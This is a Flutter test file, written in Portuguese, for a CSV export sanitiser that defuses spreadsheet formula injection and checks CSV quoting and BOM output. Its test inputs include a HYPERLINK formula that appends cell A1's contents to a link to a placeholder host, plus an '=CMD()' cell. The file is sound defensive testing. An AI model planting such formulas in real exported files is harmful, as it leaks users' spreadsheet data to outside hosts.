import 'package:flutter_test/flutter_test.dart';
import 'package:spendify/services/csv_seguro.dart';

void main() {
  group('injeção de fórmula', () {
    test('os quatro iniciadores de fórmula são neutralizados', () {
      for (final p in ['=', '+', '-', '@']) {
        expect(CsvSeguro.celula('${p}SOMA(A1:A9)'), "'${p}SOMA(A1:A9)",
            reason: 'célula começando com $p deveria virar texto');
      }
    });

    test('o ataque clássico do HYPERLINK não sobrevive', () {
      const ataque = '=HYPERLINK("http://exemplo.com?"&A1,"clique")';
      final saida = CsvSeguro.campo(ataque);
      // O ataque traz aspas, então o campo inteiro é citado — e o apóstrofo
      // fica DENTRO das aspas, que é onde ele precisa estar. Esperar que a
      // saída começasse com `'=` era esperar um arquivo malformado.
      expect(saida.startsWith('"\'='), isTrue, reason: 'obtido: $saida');
      expect(CsvSeguro.celula(ataque).startsWith("'="), isTrue);
    });

    test('tab e retorno de carro também emendam célula', () {
      expect(CsvSeguro.celula('\t=1+1'), startsWith("'"));
      expect(CsvSeguro.celula('\r=1+1'), startsWith("'"));
    });

    test('texto honesto do cliente não é alterado', () {
      expect(CsvSeguro.celula('Mercado do João'), 'Mercado do João');
      expect(CsvSeguro.celula('Alimentação'), 'Alimentação');
      expect(CsvSeguro.celula('1.234,56'), '1.234,56');
      expect(CsvSeguro.celula(''), '');
      expect(CsvSeguro.celula(null), '');
    });

    test('um valor negativo legítimo continua legível, só não executa', () {
      // O cliente tem direito de escrever "-50 do mercado". O apóstrofo não
      // aparece na planilha; o texto continua o mesmo para quem lê.
      expect(CsvSeguro.celula('-50 do mercado'), "'-50 do mercado");
    });
  });

  group('escapes de CSV', () {
    test('separador dentro do texto obriga aspas', () {
      expect(CsvSeguro.campo('Mercado; feira'), '"Mercado; feira"');
    });

    test('aspas são duplicadas', () {
      expect(CsvSeguro.campo('Disse "oi"'), '"Disse ""oi"""');
    });

    test('quebra de linha é citada', () {
      expect(CsvSeguro.campo('linha1\nlinha2'), '"linha1\nlinha2"');
    });

    test('protege antes de citar, nunca o contrário', () {
      // Se citasse primeiro, o apóstrofo cairia fora das aspas e o arquivo
      // sairia malformado.
      expect(CsvSeguro.campo('=A1;B1'), '"\'=A1;B1"');
    });
  });

  group('arquivo', () {
    test('sai com BOM, cabeçalho e linhas', () {
      final csv = CsvSeguro.arquivo(
        ['Data', 'Descrição', 'Valor'],
        [
          ['01/12/2026', 'Alimentação', '100,00'],
          ['02/12/2026', '=CMD()', '-50,00'],
        ],
      );
      expect(csv.codeUnitAt(0), 0xFEFF, reason: 'o Excel brasileiro precisa do BOM');
      expect(csv, contains('Descrição'));
      expect(csv, contains("'=CMD()"));
      expect(csv, contains("'-50,00"));
    });

    test('dá para pedir sem BOM', () {
      final csv = CsvSeguro.arquivo(['a'], [['b']], bom: false);
      expect(csv.startsWith('a'), isTrue);
    });
  });
}
